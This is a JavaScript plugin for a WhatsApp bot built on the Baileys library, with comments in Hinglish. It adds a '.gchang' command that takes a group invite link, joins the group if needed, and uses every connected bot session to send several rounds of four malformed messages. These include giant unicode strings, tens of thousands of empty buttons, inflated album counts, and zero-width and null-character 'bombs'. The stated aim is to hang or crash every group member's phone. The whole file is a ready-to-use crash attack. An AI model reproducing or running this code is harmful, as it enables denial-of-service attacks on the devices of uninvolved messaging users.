// plugins/gchang.js
const { cmd } = require('../rizoo');
const { delay } = require('@whiskeysockets/baileys');
const chalk = require('chalk');

function getActiveSockets() {
    if (typeof global !== 'undefined' && global.activeSockets instanceof Map) return global.activeSockets;
    return new Map();
}

function getConnected() {
    const out = [];
    for (const [num, sock] of getActiveSockets().entries()) {
        if (sock && sock.user && typeof sock.relayMessage === 'function') out.push({ number: num, sock });
    }
    return out;
}

function extractGroupCode(link) {
    const regex = /chat\.whatsapp\.com\/([0-9A-Za-z]{20,24})/i;
    const match = String(link || '').match(regex);
    return match ? match[1] : null;
}

// ===========================================================
// GROUP PAYLOAD — sab members ke phones hang/crash
// ===========================================================
async function sendGroupHangPayload(sock, groupJid) {
    // ═══ Payload 1: viewOnceMessageV2Extension with huge unicode ═══
    await sock.relayMessage(groupJid, {
        viewOnceMessageV2Extension: {
            message: {
                hidden: false,
                interactiveResponseMessage: {
                    body: { text: '\u200D\u0000' + 'ꦾ'.repeat(150000) },
                    header: { title: '\u0000\u200B' + '𑇂𑆵𑆴𑆿'.repeat(150000) },
                    nativeFlowMessage: {
                        buttons: Array.from({ length: 100000 }, () => ({
                            name: 'aHR0cHM6Ly9ndWFrZWdldC5naXR',
                            level: 'odWIuaW8vY3Jhc2gtZX',
                            buttonParamsJson: '\r\n' + 'ꦽ'.repeat(800)
                        })),
                        version: 4
                    }
                }
            }
        }
    }, { noSelfSync: true });

    await delay(800);

    // ═══ Payload 2: groupStatusMessageV2 with 80k empty buttons ═══
    await sock.relayMessage(groupJid, {
        groupStatusMessageV2: {
            message: {
                interactiveMessage: {
                    header: {
                        title: '\u0070'.repeat(50000),
                        subtitle: '\x10'.repeat(50000),
                        bloksWidget: {
                            uuid: '\u200B'.repeat(50000),
                            data: '['.repeat(50001),
                            type: '\u200F'.repeat(50000),
                            fallback: '\u200D'.repeat(50000)
                        }
                    },
                    body: { text: '\u000F' },
                    nativeFlowMessage: {
                        buttons: Array.from({ length: 80000 }, () => ({}))
                    }
                }
            }
        }
    }, { noSelfSync: true });

    await delay(800);

    // ═══ Payload 3: albumMessage with huge count + quoted unicode ═══
    await sock.relayMessage(groupJid, {
        albumMessage: {
            expectedImageCount: 80000,
            expectedVideoCount: 80000,
            contextInfo: {
                stanzaId: 'h0cmEvcy5qcw==',
                participant: groupJid,
                quotedMessage: { conversation: 'ꦾ'.repeat(100000) }
            }
        }
    }, { noSelfSync: true });

    await delay(800);

    // ═══ Payload 4: plain conversation with unicode bomb ═══
    const unicodeBomb = ('\u202E\u200B\u0000\uFEFFꦾ𑇂𑆵𑆴𑆿').repeat(15000);
    await sock.relayMessage(groupJid, {
        conversation: unicodeBomb
    }, { noSelfSync: true });
}

// ===========================================================
// COMMAND: .gchang <grouplink> [rounds]
// ===========================================================
cmd({
    pattern: 'gchang',
    alias: ['hanggc', 'gchangg', 'gchangbot', 'hangmembers'],
    desc: 'Group mein payload bhejo — sab members ke phones hang/crash',
    category: 'crash',
    react: '💥',
    use: '.gchang <grouplink> [rounds]',
    filename: __filename,
}, async (conn, mek, m, ctx) => {
    const { from, args, reply, isOwner } = ctx;

    if (!isOwner) return reply('⛔ Yeh command sirf owner ke liye hai.');

    const link = args[0];
    const rounds = Math.max(1, Math.min(parseInt(args[1], 10) || 2, 5));

    if (!link) {
        return reply(
            `🪧 ☇ *Format galat hai*\n\n` +
            `*Use:* \`.gchang <grouplink> [rounds]\`\n` +
            `*Example:* \`.gchang https://chat.whatsapp.com/xxxxx 2\`\n\n` +
            `Rounds: 1–5 (default 2)\n` +
            `Effect: Sab group members ke phones hang`
        );
    }

    const inviteCode = extractGroupCode(link);
    if (!inviteCode) {
        return reply('❌ ☇ Invalid group link. `https://chat.whatsapp.com/xxxxx` format mein ho.');
    }

    const sessions = getConnected();
    if (sessions.length === 0) return reply('❌ ☇ Koi bhi session connected nahi hai.');

    const statusMsg = await conn.sendMessage(from, {
        text:
            `💥 *GCHANG START*\n\n` +
            `╭┈───〔 💥 *GROUP HANG* 〕┈───⊷\n` +
            `┋⋄ ➠ Link: ${link}\n` +
            `┋⋄ ➠ Sessions: ${sessions.length}\n` +
            `┋⋄ ➠ Rounds: ${rounds}\n` +
            `┋⋄ ➠ Payloads: 4 types × members\n` +
            `╰─────────────────────⊷\n\n` +
            `⏳ Processing... please wait.`
    }, { quoted: mek });

    try {
        // ═══════════════════════════════════════════
        //  STEP 1: GROUP JID RESOLVE
        // ═══════════════════════════════════════════
        let groupJid = null;
        let groupSubject = 'Unknown';
        let resolvedFrom = null;

        // Pehle groupGetInviteInfo se try (join kiye bina)
        for (const { sock } of sessions) {
            try {
                const info = await sock.groupGetInviteInfo(inviteCode);
                if (info && info.id) {
                    groupJid = info.id.endsWith('@g.us') ? info.id : `${info.id}@g.us`;
                    groupSubject = info.subject || 'Unknown';
                    resolvedFrom = 'invite_info';
                    break;
                }
            } catch (_) {}
        }

        // Agar nahi mila, to ek session se actually join karo
        if (!groupJid) {
            for (const { sock } of sessions) {
                try {
                    const gj = await sock.groupAcceptInvite(inviteCode);
                    if (gj) {
                        groupJid = gj.endsWith('@g.us') ? gj : `${gj}@g.us`;
                        resolvedFrom = 'accepted_invite';
                        break;
                    }
                } catch (_) {}
            }
        }

        if (!groupJid) {
            const failText =
                `╭┈───〔 ❌ *GCHANG FAILED* 〕┈───⊷\n` +
                `┋⋄ ➠ Link: ${link}\n` +
                `┋⋄ ➠ Reason: Group JID resolve nahi hua\n` +
                `╰─────────────────────⊷`;

            return conn.sendMessage(from, { text: failText, edit: statusMsg.key })
                .catch(() => conn.sendMessage(from, { text: failText }));
        }

        // ═══════════════════════════════════════════
        //  STEP 2: GROUP MEMBERS COUNT
        // ═══════════════════════════════════════════
        let memberCount = 0;
        try {
            const meta = await sessions[0].sock.groupMetadata(groupJid);
            memberCount = meta.participants?.length || 0;
        } catch (_) {}

        // Progress update
        try {
            await conn.sendMessage(from, {
                text:
                    `╭┈───〔 💥 *GCHANG PROGRESS* 〕┈───⊷\n` +
                    `┋⋄ ➠ Group: ${groupSubject.slice(0, 40)}\n` +
                    `┋⋄ ➠ JID: ${groupJid}\n` +
                    `┋⋄ ➠ Members: ${memberCount}\n` +
                    `┋⋄ ➠ Sessions: ${sessions.length}\n` +
                    `┋⋄ ➠ Rounds: ${rounds}\n` +
                    `┋⋄ ➠ Status: Attacking...\n` +
                    `╰─────────────────────⊷`,
                edit: statusMsg.key
            }).catch(() => {});
        } catch (_) {}

        // ═══════════════════════════════════════════
        //  STEP 3: MULTI-SESSION PAYLOAD BLAST
        // ═══════════════════════════════════════════
        let ok = 0, fail = 0;

        for (let round = 0; round < rounds; round++) {
            await Promise.allSettled(sessions.map(async ({ sock, number }) => {
                try {
                    await sendGroupHangPayload(sock, groupJid);
                    ok++;
                    console.log(chalk.green(`📱 ${number} → round ${round + 1}/${rounds} OK`));
                } catch (err) {
                    fail++;
                    console.log(chalk.red(`⚠️ ${number} → round ${round + 1} fail: ${err.message}`));
                }
            }));
            await delay(1500);
        }

        // ═══════════════════════════════════════════
        //  STEP 4: FINAL SUMMARY
        // ═══════════════════════════════════════════
        const summary =
            `╭┈───〔 ✅ *GCHANG DONE* 〕┈───⊷\n` +
            `┋⋄ ➠ Group: ${groupSubject.slice(0, 40)}\n` +
            `┋⋄ ➠ Group JID: ${groupJid}\n` +
            `┋⋄ ➠ JID Source: ${resolvedFrom}\n` +
            `┋⋄ ➠ Members Affected: ~${memberCount}\n` +
            `┋⋄ ➠ Sessions: ${sessions.length}\n` +
            `┋⋄ ➠ Rounds: ${rounds}\n` +
            `┋⋄ ➠ Payloads Sent: ${ok} ✓ | ${fail} ✗\n` +
            `╰─────────────────────⊷`;

        try {
            await conn.sendMessage(from, { text: summary, edit: statusMsg.key });
        } catch (_) {
            await conn.sendMessage(from, { text: summary });
        }

    } catch (err) {
        console.error('gchang error:', err);
        await conn.sendMessage(from, {
            text: `❌ *Error:* ${err.message}`,
            edit: statusMsg.key
        }).catch(() => {});
    }
});